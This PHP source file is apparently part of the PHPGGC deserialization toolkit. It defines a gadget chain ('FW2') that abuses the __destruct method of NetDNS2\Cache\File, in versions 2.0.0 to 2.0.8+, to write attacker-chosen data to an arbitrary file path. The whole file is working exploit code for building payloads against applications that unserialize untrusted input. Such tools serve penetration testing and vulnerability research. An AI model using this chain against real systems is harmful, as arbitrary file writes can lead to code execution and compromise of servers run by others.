<?php

namespace GadgetChain\NetDNS2;

class FW2 extends \PHPGGC\GadgetChain\FileWrite
{
    public static $version = '2.0.0 <= 2.0.8+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The data is written inside a serialized array, so the file contains
    a few bytes before and after it.';

    public function generate(array $parameters)
    {
        return new \NetDNS2\Cache\File(
            $parameters['remote_path'],
            $parameters['data']
        );
    }
}
